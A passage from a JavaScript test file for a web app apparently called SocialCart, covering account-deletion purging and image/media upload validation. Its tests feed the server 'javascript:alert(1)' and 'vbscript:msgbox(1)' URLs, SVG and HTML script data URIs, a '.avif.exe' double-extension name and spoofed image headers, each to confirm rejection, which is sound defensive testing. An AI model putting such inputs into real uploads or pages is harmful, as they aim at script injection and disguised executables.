            a2DelBPost.status === 403 && a2DelBProd.status === 403 && a2DelCRev.status === 403 && bSellerDelCRev.status === 200 &&
            newConvSeparate && oldConvStillDeleted,
            'حذف شامل لحساب المستخدم مع إبقاء معاملات ومحادثات الطرف الآخر بوسم «الحساب محذوف» وقفل الإرسال (403) ومنع إعادة الربط عند إعادة التسجيل بنفس الاسم والإيميل',
            `del=${casDelRes.status}, cAlive=${cStillAlive.status}, otpCleared=${otpMapsCleared}, post=${aPostGone}/${aCommentGone}/${aLikeGoneFromPost}, prod=${aProdGone}/${aRevGone}/${aLikeGoneFromProd}, cart=${aProdRemovedFromBCart}, ord=${ordPreserved}, conv=${convPreservedAndMarked}, send=${sendBlocked.status}, newUid=${newUidDifferent}, a2Ord=${(a2BuyerOrders.json||[]).length}/${(a2SellerOrders.json||[]).length}, a2Conv=${(a2Convs.json||[]).length}, a2Legacy=${(a2LegacyConvs.json||[]).some(c=>c.id===convAB)}, delB=${a2DelBPost.status}/${a2DelBProd.status}/${a2DelCRev.status}/${bSellerDelCRev.status}, newConv=${newConvSeparate}/${oldConvStillDeleted}`);
    
          // Delete B as well — verify both-party deleted old orders & old conversation are permanently purged!
          const casBDelRes = await req(esCas2.base, 'POST', '/api/auth/delete-account', {
            userId: casB.user.id, password: 'CasB#StrongPass1'
          }, { Cookie: casB.cookie });
          const ordersAllDisk = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'orders.json'), 'utf8'));
          const convsAllDisk = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'conversations.json'), 'utf8'));
          const oldOrdersPurged = !ordersAllDisk.some(o => o.id === orderBFromA || o.id === orderAFromB);
          const oldConvPurged = !convsAllDisk.some(c => c.id === convAB);
          const a2NewConvKept = convsAllDisk.some(c => c.id === newConvId && c.creatorDeleted === true);
          record('7.both-deleted-purge', 7,
            casBDelRes.status === 200 && oldOrdersPurged && oldConvPurged && a2NewConvKept,
            'حذف الطلبات والمحادثة القديمة نهائياً بعد حذف الطرفين مع إبقاء المحادثة الجديدة لحساب A2 موسومة بـ «الحساب محذوف» للطرف الثاني',
            `bDel=${casBDelRes.status}, oldOrdersPurged=${oldOrdersPurged}, oldConvPurged=${oldConvPurged}, a2NewConvKept=${a2NewConvKept}`);
          await esCas2.stop();
        } finally {
          await esCas.stop();
        }
      } finally {
        restoreDataDir(snap);
      }
    
      const summary = {
        total: results.length,
        pass: results.filter(r => r.status === 'PASS').length,
        fail: results.filter(r => r.status === 'FAIL').length
      };
      console.log(JSON.stringify({ summary, results }, null, 2));
      const passText = ANSI.boldGreen(`✅ ${summary.pass} PASS`);
      const failText = summary.fail > 0 ? ANSI.boldRed(`❌ ${summary.fail} FAIL`) : ANSI.green(`✅ ${summary.fail} FAIL`);
      console.log(`SUMMARY (${summary.total}): ${passText} | ${failText}`);
      if (summary.fail > 0) {
        __suiteExit(1);
      }
    }
    
    await main().catch(err => {
      console.error(ANSI.boldRed('❌ AUTH_SECURITY_FULL_ERROR:'), err);
      __suiteExit(1);
    });
    
  } finally {

  }
}


// ============================================================================
// SUITE: suite_image_api
// ============================================================================
async function suite_image_api(__suiteExit) {
  const __prev_IMAGE_TEST_PORT = process.env.IMAGE_TEST_PORT; process.env.IMAGE_TEST_PORT = "3199";
  try {
    
    
    
    
    
    // Comprehensive WebP/AVIF, Image Compression Security, & Media Validation Test Suite
    // Runs against an isolated temp SOCIALCART_DATA_DIR and dedicated port so /data is never modified.
    
    const PORT = Number(process.env.IMAGE_TEST_PORT) || 3199;
    const BASE_URL = `http://127.0.0.1:${PORT}`;
    const DIST_SERVER = path.join(process.cwd(), 'dist', 'server.cjs');
    const TEMP_DATA_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'socialcart-img-test-'));
    const TEST_BOT_SECRET = 'socialcart_img_test_secret_0123456789abcdef';
    const SESSION_SECRET = crypto.randomBytes(32).toString('hex');
    
    const results = [];
    let passed = 0;
    let failed = 0;
    
    function check(name, ok, detail = '') {
      results.push({ name, ok, detail });
      if (ok) {
        passed += 1;
        console.log(`✅ [PASS] ${name}`);
      } else {
        failed += 1;
        console.error(`❌ [FAIL] ${name}${detail ? ` — ${detail}` : ''}`);
      }
    }
    
    async function req(method, route, body, headers = {}) {
      const res = await fetch(`${BASE_URL}${route}`, {
        method,
        headers: {
          ...(body !== undefined ? { 'Content-Type': 'application/json' } : {}),
          ...headers,
        },
        body: body !== undefined ? JSON.stringify(body) : undefined,
      });
      let json = null;
      try {
        json = await res.json();
      } catch {}
      return { status: res.status, json, headers: res.headers };
    }
    
    function extractSessionCookie(headers) {
      const raw = typeof headers.getSetCookie === 'function'
        ? headers.getSetCookie()
        : (headers.get('set-cookie') ? [headers.get('set-cookie')] : []);
      const pair = raw
        .map((c) => c.split(';')[0].trim())
        .find((p) => p.startsWith('sc_session='));
      return pair || '';
    }
    
    async function waitForServer(timeoutMs = 15000) {
      const deadline = Date.now() + timeoutMs;
      while (Date.now() < deadline) {
        try {
          const res = await fetch(`${BASE_URL}/api/health`);
          if (res.ok) return;
        } catch {}
        await new Promise((r) => setTimeout(r, 150));
      }
      throw new Error(`Test server did not start on ${BASE_URL}`);
    }
    
    async function registerUser(tag) {
      const runId = `${tag}_${Date.now().toString().slice(-6)}`;
      const email = `${runId}@gmail.com`;
      const username = `img_${runId}`.slice(0, 20);
      const password = 'StrongImgPassword#123';
      const commonHeaders = {
        'X-Live-Test-Secret': TEST_BOT_SECRET,
        'User-Agent': 'Mozilla/5.0 SocialCart-ImageTest/1.0',
        'Accept-Language': 'ar,en;q=0.9',
      };
    
      const reg = await req('POST', '/api/users', {
        displayName: `Img Tester ${tag}`,
        username,
        email,
        password,
      }, commonHeaders);
    
      const createdUser = reg.json?.user || reg.json;
      let cookie = extractSessionCookie(reg.headers);
      if (!cookie && (reg.status === 200 || reg.status === 201)) {
        const login = await req('POST', '/api/auth/login', {
          identifier: email,
          password,
        }, commonHeaders);
        cookie = extractSessionCookie(login.headers);
      }
    
      if ((reg.status !== 200 && reg.status !== 201) || !cookie || !createdUser?.id) {
        throw new Error(`Failed to register ${tag}: status=${reg.status} body=${JSON.stringify(reg.json)}`);
      }
      return { user: createdUser, cookie };
    }
    
    async function runUnitChecks() {
      const { execFileSync } = await import('node:child_process');
      const script = `
        import { isSafeImageDataUrl } from './serverAuthSecurity';
        import {
          detectImageMime,
          isSupportedUploadImage,
          getImageExtensionFromUrl,
          estimateDataUrlBytes,
          isSafeClientDataImageUrl,
        } from './src/utils/imageUtils';
        import { scanUrlOrFile } from './src/utils/security';
        import { getSafeMediaUrl } from './src/utils/urlUtils';
    
        const mk = (mime, buf) => 'data:' + mime + ';base64,' + buf.toString('base64');
        const validWebp = mk('image/webp', Buffer.from('RIFF\\x24\\x00\\x00\\x00WEBPVP8 \\x18\\x00\\x00\\x00', 'binary'));
        const validAvif = mk('image/avif', Buffer.from('\\x00\\x00\\x00\\x1cftypavif\\x00\\x00\\x00\\x00avifmif1', 'binary'));
        const validAvifCompat = mk('image/avif', Buffer.from('\\x00\\x00\\x00\\x1cftypmp41\\x00\\x00\\x00\\x00mif1avif', 'binary'));
        const validPng = mk('image/png', Buffer.from('\\x89PNG\\r\\n\\x1a\\n\\x00\\x00\\x00\\rIHDR', 'binary'));
        const validJpg = mk('image/jpeg', Buffer.from('\\xff\\xd8\\xff\\xe0\\x00\\x10JFIF\\x00\\x01\\x01\\x00', 'binary'));
        const validGif = mk('image/gif', Buffer.from('GIF89a\\x01\\x00\\x01\\x00\\x80\\x00\\x00', 'binary'));
        const spoofedWebp = mk('image/webp', Buffer.from('NOT_A_REAL_IMAGE_PAYLOAD_1234', 'utf8'));
        const spoofedAvif = mk('image/avif', Buffer.from('FAKE_AVIF_HEADER_PAYLOAD_1234', 'utf8'));
        const svgUri = 'data:image/svg+xml;base64,PHN2Zz4=';
        const htmlUri = 'data:text/html;base64,PHNjcmlwdD4=';
        const oversizedWebp = mk('image/webp', Buffer.concat([
          Buffer.from('RIFF\\x24\\x00\\x00\\x00WEBPVP8 ', 'binary'),
          Buffer.alloc(2 * 1024 * 1024 + 64, 0x41)
        ]));
        const badPadMod = validWebp.slice(0, -1);
        const badPadMiddle = 'data:image/webp;base64,UklGRiQAAAB=XRUJQVlA4IBgAAAA=';
        const badPadTriple = 'data:image/webp;base64,UklGRiQAAABXRUJQVlA4IBgA===';
        const badShort = mk('image/png', Buffer.from('\\x89PNG', 'binary'));
    
        const cases = [
          ['unit: valid WebP signature accepted', isSafeImageDataUrl(validWebp).valid === true],
          ['unit: valid AVIF major brand accepted', isSafeImageDataUrl(validAvif).valid === true],
          ['unit: valid AVIF compatible brand accepted', isSafeImageDataUrl(validAvifCompat).valid === true],
          ['unit: valid PNG signature accepted', isSafeImageDataUrl(validPng).valid === true],
          ['unit: valid JPEG signature accepted', isSafeImageDataUrl(validJpg).valid === true],
          ['unit: valid GIF signature accepted', isSafeImageDataUrl(validGif).valid === true],
          ['unit: spoofed WebP magic bytes rejected', isSafeImageDataUrl(spoofedWebp).valid === false],
          ['unit: spoofed AVIF magic bytes rejected', isSafeImageDataUrl(spoofedAvif).valid === false],
          ['unit: SVG data URI rejected', isSafeImageDataUrl(svgUri).valid === false],
          ['unit: HTML data URI rejected', isSafeImageDataUrl(htmlUri).valid === false],
          ['unit: >2MB WebP rejected by server validator', isSafeImageDataUrl(oversizedWebp).valid === false],
          ['unit: malformed base64 length rejected', isSafeImageDataUrl(badPadMod).valid === false],
          ['unit: base64 = in middle rejected', isSafeImageDataUrl(badPadMiddle).valid === false],
          ['unit: base64 triple === rejected', isSafeImageDataUrl(badPadTriple).valid === false],
          ['unit: truncated image header rejected', isSafeImageDataUrl(badShort).valid === false],
          ['unit: detectImageMime resolves .avif when file.type empty', detectImageMime({ type: '', name: 'pic.avif' }) === 'image/avif'],
          ['unit: detectImageMime resolves .webp when file.type empty', detectImageMime({ type: '', name: 'pic.webp' }) === 'image/webp'],
          ['unit: detectImageMime normalizes image/jpg', detectImageMime({ type: 'image/jpg', name: 'a.jpg' }) === 'image/jpeg'],
          ['unit: isSupportedUploadImage rejects SVG MIME', isSupportedUploadImage({ type: 'image/svg+xml', name: 'x.svg' }) === false],
          ['unit: isSupportedUploadImage rejects SVG ext with empty type', isSupportedUploadImage({ type: '', name: 'x.svg' }) === false],
          ['unit: isSupportedUploadImage accepts AVIF with empty type', isSupportedUploadImage({ type: '', name: 'x.avif' }) === true],
          ['unit: isSupportedUploadImage rejects HEIC', isSupportedUploadImage({ type: 'image/heic', name: 'x.heic' }) === false],
          ['unit: getImageExtensionFromUrl returns webp', getImageExtensionFromUrl(validWebp) === 'webp'],
          ['unit: getImageExtensionFromUrl returns avif', getImageExtensionFromUrl(validAvif) === 'avif'],
          ['unit: getImageExtensionFromUrl returns png', getImageExtensionFromUrl(validPng) === 'png'],
          ['unit: getImageExtensionFromUrl returns gif', getImageExtensionFromUrl(validGif) === 'gif'],
          ['unit: getImageExtensionFromUrl detects ?fm=avif', getImageExtensionFromUrl('https://images.unsplash.com/photo-1?fm=avif&w=400') === 'avif'],
          ['unit: getImageExtensionFromUrl detects video mp4', getImageExtensionFromUrl('https://cdn.example.com/clip.mp4', 'video') === 'mp4'],
          ['unit: estimateDataUrlBytes accounts for padding', estimateDataUrlBytes(mk('image/png', Buffer.alloc(13, 1))) === 13],
          ['unit: isSafeClientDataImageUrl allows AVIF & blocks SVG', isSafeClientDataImageUrl(validAvif) === true && isSafeClientDataImageUrl(svgUri) === false],
          ['unit: scanUrlOrFile blocks SVG data URI', scanUrlOrFile(svgUri).isSafe === false],
          ['unit: scanUrlOrFile blocks photo.avif.exe double ext', scanUrlOrFile('photo.avif.exe').isSafe === false],
          ['unit: scanUrlOrFile allows valid WebP data URI', scanUrlOrFile(validWebp).isSafe === true],
          ['unit: getSafeMediaUrl allows WebP & AVIF and blocks SVG', getSafeMediaUrl(validWebp) === validWebp && getSafeMediaUrl(validAvif) === validAvif && getSafeMediaUrl(svgUri) === ''],
        ];
        console.log(JSON.stringify(cases));
      `;
      const out = execFileSync('npx', ['tsx', '-e', script], { encoding: 'utf8' });
      const cases = JSON.parse(out.trim().split('\n').pop());
      for (const [name, ok] of cases) {
        check(name, ok);
      }
    }
    
    async function runStaticWiringChecks() {
      const read = (rel) => fs.readFileSync(path.join(process.cwd(), rel), 'utf8');
      const postModal = read('src/components/CreatePostModal.tsx');
      const prodModal = read('src/components/CreateProductModal.tsx');
      const msgHub = read('src/components/MessagesHub.tsx');
      const profileView = read('src/components/ProfileView.tsx');
      const lightbox = read('src/components/MediaLightboxModal.tsx');
      const mediaSk = read('src/components/MediaWithSkeleton.tsx');
      const viteCfg = read('vite.config.ts');
      const robot = read('src/components/RobotVerification.tsx');
    
      check('wiring: CreatePostModal uses compressImageToWebP & ACCEPTED_MEDIA_TYPES',
        postModal.includes('compressImageToWebP') && postModal.includes('ACCEPTED_MEDIA_TYPES') && !postModal.includes('accept="image/*,video/*"'));
      check('wiring: CreateProductModal uses compressImageToWebP & ACCEPTED_MEDIA_TYPES',
        prodModal.includes('compressImageToWebP') && prodModal.includes('ACCEPTED_MEDIA_TYPES') && !prodModal.includes('accept="image/*,video/*"'));
      check('wiring: MessagesHub uses compressImageToWebP & ACCEPTED_MEDIA_TYPES',
        msgHub.includes('compressImageToWebP') && msgHub.includes('ACCEPTED_MEDIA_TYPES') && !msgHub.includes('accept="image/*,video/*"'));
      check('wiring: ProfileView uses compressImageToWebP, ACCEPTED_IMAGE_TYPES, and 700KB GIF limit',
        profileView.includes('compressImageToWebP') && profileView.includes('ACCEPTED_IMAGE_TYPES') && profileView.includes('maxGifBytes: 700 * 1024') && profileView.includes('isCompressingAvatar'));
      check('wiring: MediaLightboxModal handles avif & dynamic download extension',
        lightbox.includes('avif') && lightbox.includes('getImageExtensionFromUrl') && !lightbox.includes(".mp4' : 'jpg'"));
      check('wiring: ImageWithSkeleton sets decoding="async"',
        mediaSk.includes('decoding="async"'));
      check('wiring: vite.config.ts maps .avif to image/avif',
        viteCfg.includes("'.avif': 'image/avif'"));
      check('wiring: RobotVerification SVG captcha preserved untouched',
        robot.includes('data:image/svg+xml;utf8,'));
    }
    
    async function runApiTests() {
      if (!fs.existsSync(DIST_SERVER)) {
        throw new Error('dist/server.cjs not found. Run npm run build first.');
      }
    
      const serverProc = spawn('node', [DIST_SERVER], {
        env: {
          ...process.env,
          NODE_ENV: 'production',
          PORT: String(PORT),
          SOCIALCART_DATA_DIR: TEMP_DATA_DIR,
          SESSION_SECRET,
          LIVE_TEST_BOT_SECRET: TEST_BOT_SECRET,
        },
        stdio: ['ignore', 'pipe', 'pipe'],
      });
    
      try {
        await waitForServer();
    
        const userA = await registerUser('a');
        const userB = await registerUser('b');
        const cookieA = { Cookie: userA.cookie };
    
        const mk = (mime, buf) => `data:${mime};base64,${buf.toString('base64')}`;
        const validWebp = mk('image/webp', Buffer.from('RIFF\x24\x00\x00\x00WEBPVP8 \x18\x00\x00\x00', 'binary'));
        const validAvif = mk('image/avif', Buffer.from('\x00\x00\x00\x1cftypavif\x00\x00\x00\x00avifmif1', 'binary'));
        const validPng = mk('image/png', Buffer.from('\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR', 'binary'));
        const spoofedWebp = mk('image/webp', Buffer.from('NOT_A_REAL_IMAGE_PAYLOAD_1234', 'utf8'));
        const spoofedAvif = mk('image/avif', Buffer.from('FAKE_AVIF_HEADER_PAYLOAD_1234', 'utf8'));
        const svgUri = 'data:image/svg+xml;base64,PHN2Zz4=';
        const badPadMiddle = 'data:image/webp;base64,UklGRiQAAAB=XRUJQVlA4IBgAAAA=';
    
        // 1. update-profile avatar checks
        const avWebpOk = await req('POST', '/api/auth/update-profile', { avatar: validWebp }, cookieA);
        const avAvifOk = await req('POST', '/api/auth/update-profile', { avatar: validAvif }, cookieA);
        const avSvgBad = await req('POST', '/api/auth/update-profile', { avatar: svgUri }, cookieA);
        const avSpoofWebpBad = await req('POST', '/api/auth/update-profile', { avatar: spoofedWebp }, cookieA);
        const avSpoofAvifBad = await req('POST', '/api/auth/update-profile', { avatar: spoofedAvif }, cookieA);
        const avBadPadBad = await req('POST', '/api/auth/update-profile', { avatar: badPadMiddle }, cookieA);
        check('api: update-profile accepts valid WebP avatar', avWebpOk.status === 200, `status=${avWebpOk.status}`);
        check('api: update-profile accepts valid AVIF avatar', avAvifOk.status === 200, `status=${avAvifOk.status}`);
        check('api: update-profile rejects SVG avatar', avSvgBad.status === 400, `status=${avSvgBad.status}`);
        check('api: update-profile rejects spoofed WebP avatar', avSpoofWebpBad.status === 400, `status=${avSpoofWebpBad.status}`);
        check('api: update-profile rejects spoofed AVIF avatar', avSpoofAvifBad.status === 400, `status=${avSpoofAvifBad.status}`);
        check('api: update-profile rejects malformed base64 avatar', avBadPadBad.status === 400, `status=${avBadPadBad.status}`);
    
        // 2. POST /api/users avatar check
        const usersBadAv = await req('POST', '/api/users', { id: userA.user.id, avatar: spoofedAvif }, cookieA);
        const usersOkAv = await req('POST', '/api/users', { id: userA.user.id, avatar: validAvif }, cookieA);
        check('api: POST /api/users rejects spoofed AVIF avatar', usersBadAv.status === 400, `status=${usersBadAv.status}`);
        check('api: POST /api/users accepts valid AVIF avatar', usersOkAv.status === 200, `status=${usersOkAv.status}`);
    
        // 3. POST /api/posts media checks
        const postWebpOk = await req('POST', '/api/posts', {
          title: 'WebP Post',
          description: 'Valid WebP media',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'image', url: validWebp }],
        }, cookieA);
        const postAvifOk = await req('POST', '/api/posts', {
          title: 'AVIF Post',
          description: 'Valid AVIF media',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'image', url: validAvif }],
        }, cookieA);
        const postSvgBad = await req('POST', '/api/posts', {
          title: 'SVG Post',
          description: 'Should fail',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'image', url: svgUri }],
        }, cookieA);
        const postSpoofBad = await req('POST', '/api/posts', {
          title: 'Spoof Post',
          description: 'Should fail',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'image', url: spoofedWebp }],
        }, cookieA);
        const postTypeMismatchBad = await req('POST', '/api/posts', {
          title: 'Mismatch Post',
          description: 'Image URI inside video type',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'video', url: validPng }],
        }, cookieA);
        check('api: POST /api/posts accepts valid WebP media', postWebpOk.status === 200, `status=${postWebpOk.status}`);
        check('api: POST /api/posts accepts valid AVIF media', postAvifOk.status === 200, `status=${postAvifOk.status}`);
        check('api: POST /api/posts rejects SVG media', postSvgBad.status === 400, `status=${postSvgBad.status}`);
        check('api: POST /api/posts rejects spoofed WebP media', postSpoofBad.status === 400, `status=${postSpoofBad.status}`);
        check('api: POST /api/posts rejects image data URI marked as video', postTypeMismatchBad.status === 400, `status=${postTypeMismatchBad.status}`);
    
        // 4. POST /api/products media checks
        const prodOk = await req('POST', '/api/products', {
          title: 'WebP Product',
          description: 'Valid WebP & AVIF media',
          price: 19,
          media: [
            { id: `prod_med_${crypto.randomUUID()}`, type: 'image', url: validWebp },
            { id: `prod_med_${crypto.randomUUID()}`, type: 'image', url: validAvif },
          ],
        }, cookieA);
        const prodSvgBad = await req('POST', '/api/products', {
          title: 'SVG Product',
          description: 'Should fail',
          price: 19,
          media: [{ id: `prod_med_${crypto.randomUUID()}`, type: 'image', url: svgUri }],
        }, cookieA);
        const prodSpoofBad = await req('POST', '/api/products', {
          title: 'Spoof Product',
          description: 'Should fail',
          price: 19,
          media: [{ id: `prod_med_${crypto.randomUUID()}`, type: 'image', url: spoofedAvif }],
        }, cookieA);
        check('api: POST /api/products accepts valid WebP & AVIF media', prodOk.status === 200, `status=${prodOk.status}`);
        check('api: POST /api/products rejects SVG media', prodSvgBad.status === 400, `status=${prodSvgBad.status}`);
        check('api: POST /api/products rejects spoofed AVIF media', prodSpoofBad.status === 400, `status=${prodSpoofBad.status}`);
    
        // 5. Conversations & messages media checks (including alias /conversations)
        const convId = `conv_${crypto.randomUUID()}`;
        const convSvgBad = await req('POST', '/api/conversations', {
          id: convId,
          type: 'social',
          participantId: userB.user.id,
          messages: [{ id: `msg_${crypto.randomUUID()}`, text: 'bad', media: [{ id: `chat_med_${crypto.randomUUID()}`, type: 'image', url: svgUri }] }],
        }, cookieA);
        const convOk = await req('POST', '/api/conversations', {
          id: convId,
          type: 'social',
          participantId: userB.user.id,
          messages: [{ id: `msg_${crypto.randomUUID()}`, text: 'good', media: [{ id: `chat_med_${crypto.randomUUID()}`, type: 'image', url: validWebp }] }],
        }, cookieA);
        const msgBad = await req('POST', `/api/conversations/${convId}/messages`, {
          message: { id: `msg_${crypto.randomUUID()}`, text: 'spoof', media: [{ id: `chat_med_${crypto.randomUUID()}`, type: 'image', url: spoofedWebp }] },
        }, cookieA);
        const msgAliasOk = await req('POST', `/conversations/${convId}/messages`, {
          message: { id: `msg_${crypto.randomUUID()}`, text: 'avif ok', media: [{ id: `chat_med_${crypto.randomUUID()}`, type: 'image', url: validAvif }] },
        }, cookieA);
        check('api: POST /api/conversations rejects SVG attachment', convSvgBad.status === 400, `status=${convSvgBad.status}`);
        check('api: POST /api/conversations accepts valid WebP attachment', convOk.status === 200, `status=${convOk.status}`);
        check('api: POST /api/conversations/:id/messages rejects spoofed attachment', msgBad.status === 400, `status=${msgBad.status}`);
        check('api: POST /conversations/:id/messages alias accepts valid AVIF attachment', msgAliasOk.status === 200, `status=${msgAliasOk.status}`);
    
        // 6. Security scan endpoints + large bodies (>1MB) + trailing slash
        const scanLargeUrl = await req('POST', '/api/security/scan-url/', {
          url: validAvif,
          type: 'image',
          pad: 'a'.repeat(1_200_000),
        });
        const scanLargeContent = await req('POST', '/api/security/scan-content', {
          text: 'ok',
          mediaUrls: [validWebp],
          pad: 'b'.repeat(1_200_000),
        });
        const scanSvg = await req('POST', '/api/security/scan-url', { url: svgUri, type: 'image' });
        const scanSpoof = await req('POST', '/api/security/scan-url', { url: spoofedWebp, type: 'image' });
        const scanBadPad = await req('POST', '/api/security/scan-url', { url: badPadMiddle, type: 'image' });
        const scanDoubleExt = await req('POST', '/api/security/scan-url', { url: 'photo.avif.exe', type: 'image' });
    
        check('api: /api/security/scan-url/ handles >1MB body & allows valid AVIF (score=100)',
          scanLargeUrl.status === 200 && scanLargeUrl.json?.isSafe === true && scanLargeUrl.json?.score === 100,
          `status=${scanLargeUrl.status} isSafe=${scanLargeUrl.json?.isSafe} score=${scanLargeUrl.json?.score}`);
        check('api: /api/security/scan-content handles >1MB body & allows valid WebP (score=100)',
          scanLargeContent.status === 200 && scanLargeContent.json?.isSafe === true && scanLargeContent.json?.score === 100,
          `status=${scanLargeContent.status} isSafe=${scanLargeContent.json?.isSafe} score=${scanLargeContent.json?.score}`);
        check('api: /api/security/scan-url blocks SVG data URI',
          scanSvg.status === 200 && scanSvg.json?.isSafe === false);
        check('api: /api/security/scan-url blocks spoofed WebP (score=20)',
          scanSpoof.status === 200 && scanSpoof.json?.isSafe === false && scanSpoof.json?.score === 20,
          `status=${scanSpoof.status} isSafe=${scanSpoof.json?.isSafe} score=${scanSpoof.json?.score}`);
        check('api: /api/security/scan-url blocks malformed base64 padding',
          scanBadPad.status === 200 && scanBadPad.json?.isSafe === false);
        check('api: /api/security/scan-url blocks .avif.exe double extension',
          scanDoubleExt.status === 200 && scanDoubleExt.json?.isSafe === false);
    
        // 7. Extra validateMediaList checks (missing type, video mime, javascript:/vbscript:, update conversation branch)
        const validVideoMp4 = 'data:video/mp4;base64,AAAAIGZ0eXBpc29tAAACAGlzb21pc28y';
        const badVideoQt = 'data:video/quicktime;base64,AAAAIGZ0eXBxdCAg';
        const postMissingTypeSpoof = await req('POST', '/api/posts', {
          title: 'Missing Type Spoof',
          description: 'No type specified',
          media: [{ id: `med_${crypto.randomUUID()}`, url: spoofedAvif }],
        }, cookieA);
        const postVideoOk = await req('POST', '/api/posts', {
          title: 'Valid MP4 Data URI',
          description: 'Inline mp4',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'video', url: validVideoMp4 }],
        }, cookieA);
        const postVideoQtBad = await req('POST', '/api/posts', {
          title: 'Unsupported QT',
          description: 'Should fail',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'video', url: badVideoQt }],
        }, cookieA);
        const postJsBad = await req('POST', '/api/posts', {
          title: 'JS Protocol',
          description: 'Should fail',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'image', url: 'javascript:alert(1)' }],
        }, cookieA);
        const postVbBad = await req('POST', '/api/posts', {
          title: 'VB Protocol',
          description: 'Should fail',
          media: [{ id: `med_${crypto.randomUUID()}`, type: 'image', url: 'vbscript:msgbox(1)' }],
        }, cookieA);
        const convUpdateBad = await req('POST', '/api/conversations', {
          id: convId,
          type: 'social',
          participantId: userB.user.id,
          messages: [{ id: `msg_${crypto.randomUUID()}`, text: 'bad update', media: [{ id: `chat_med_${crypto.randomUUID()}`, type: 'image', url: spoofedAvif }] }],
        }, cookieA);
    
        check('api: POST /api/posts rejects spoofed AVIF when media type is omitted', postMissingTypeSpoof.status === 400, `status=${postMissingTypeSpoof.status}`);
        check('api: POST /api/posts accepts data:video/mp4;base64,...', postVideoOk.status === 200, `status=${postVideoOk.status}`);
        check('api: POST /api/posts rejects unsupported data:video/quicktime;base64,...', postVideoQtBad.status === 400, `status=${postVideoQtBad.status}`);
        check('api: POST /api/posts rejects javascript: & vbscript: media URLs', postJsBad.status === 400 && postVbBad.status === 400, `js=${postJsBad.status} vb=${postVbBad.status}`);
        check('api: POST /api/conversations update branch rejects spoofed AVIF attachment', convUpdateBad.status === 400, `status=${convUpdateBad.status}`);
    
        // 8. sanitizeStringValue roundtrip check: stored WebP/AVIF data URI returned intact
        const postsGet = await req('GET', '/api/posts', undefined, cookieA);
        const postsList = Array.isArray(postsGet.json) ? postsGet.json : (postsGet.json?.posts || []);
        const foundAvif = postsList.some((p) => (p.media || []).some((m) => m.url === validAvif));
        const prodsGet = await req('GET', '/api/products', undefined, cookieA);
        const prodsList = Array.isArray(prodsGet.json) ? prodsGet.json : (prodsGet.json?.products || []);
        const foundProdWebp = prodsList.some((p) => (p.media || []).some((m) => m.url === validWebp));
        check('api: stored AVIF/WebP data URIs survive sanitizeStringValue intact', foundAvif && foundProdWebp, `avif=${foundAvif} webp=${foundProdWebp}`);
    
        // 9. Body size limits (413): >1MB rejected on standard route, >5MB rejected on large routes
        const stdOver1Mb = await req('POST', '/api/auth/login', { identifier: 'x@gmail.com', password: 'a', pad: 'z'.repeat(1_200_000) });
        const scanOver5Mb = await req('POST', '/api/security/scan-url', { url: validWebp, pad: 'z'.repeat(5_300_000) });
        const postOver5Mb = await req('POST', '/api/posts', { title: 'Big', description: 'Too big', pad: 'z'.repeat(5_300_000) }, cookieA);
        const convOver5Mb = await req('POST', `/conversations/${convId}/messages`, { message: { id: `msg_${crypto.randomUUID()}`, text: 'x', pad: 'z'.repeat(5_300_000) } }, cookieA);
        check('api: standard route rejects >1MB with 413', stdOver1Mb.status === 413, `status=${stdOver1Mb.status}`);
        check('api: large routes reject >5MB with 413', scanOver5Mb.status === 413 && postOver5Mb.status === 413 && convOver5Mb.status === 413,
          `scan=${scanOver5Mb.status} post=${postOver5Mb.status} conv=${convOver5Mb.status}`);
      } finally {
        serverProc.kill('SIGTERM');
        await new Promise((r) => setTimeout(r, 250));
        try {
          fs.rmSync(TEMP_DATA_DIR, { recursive: true, force: true });
        } catch {}
      }
    }
    
    async function main() {
      try {
        await runApiTests();
      } catch (err) {
        failed += 1;
        console.error('❌ [FATAL]', err?.message || err);
      }
    
      console.log(`\nImage WebP/AVIF Suite Summary: ${passed} passed, ${failed} failed (total ${passed + failed})`);
      __suiteExit(failed > 0 ? 1 : 0);
    }
    
    await main();
  } finally {
  if (__prev_IMAGE_TEST_PORT === undefined) delete process.env.IMAGE_TEST_PORT; else process.env.IMAGE_TEST_PORT = __prev_IMAGE_TEST_PORT;
  }
}


// ============================================================================
// SUITE: suite_unicode_api
// ============================================================================
async function suite_unicode_api(__suiteExit) {
  const __prev_UNICODE_TEST_PORT = process.env.UNICODE_TEST_PORT; process.env.UNICODE_TEST_PORT = "3291";
  const __prev_UNICODE_PROD_PORT = process.env.UNICODE_PROD_PORT; process.env.UNICODE_PROD_PORT = "3292";
  try {
    
    
    
    
    
    
    const ROOT = process.cwd();
    const RUN_ID = Date.now().toString(36) + crypto.randomBytes(2).toString('hex');
    const TEST_SECRET = `unicode_sec_${crypto.randomBytes(16).toString('hex')}`;
    const PORT_MAIN = Number(process.env.UNICODE_TEST_PORT || 3291);
    const PORT_PROD = Number(process.env.UNICODE_PROD_PORT || 3292);
    const BASE_URL = `http://127.0.0.1:${PORT_MAIN}`;
    const PROD_URL = `http://127.0.0.1:${PORT_PROD}`;
    
    const results = [];
    let passCount = 0;
    let failCount = 0;
    
    function record(layer, id, name, ok, detail = '') {
      if (ok) passCount++;
      else failCount++;
      results.push({ layer, id, name, ok, detail });
      const tag = ok ? '✅ PASS' : '❌ FAIL';
      console.log(`${tag} [${layer}] ${id} ${name}${!ok && detail ? ` — ${detail}` : ''}`);
    }
    
    function createIsolatedDataDir(label) {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), `sc-unicode-${label}-`));
      for (const f of ['posts.json', 'products.json', 'users.json', 'orders.json', 'conversations.json', 'revoked_users.json']) {
        fs.writeFileSync(path.join(dir, f), '[]', 'utf8');
      }
      for (const f of ['carts.json', 'sessions.json', 'revoked_tokens.json']) {
        fs.writeFileSync(path.join(dir, f), '{}', 'utf8');
      }
      fs.writeFileSync(
        path.join(dir, 'auth_security_state.json'),
        JSON.stringify({
          throttles: {},
          otpRates: {},
          pendingEmailChanges: {},
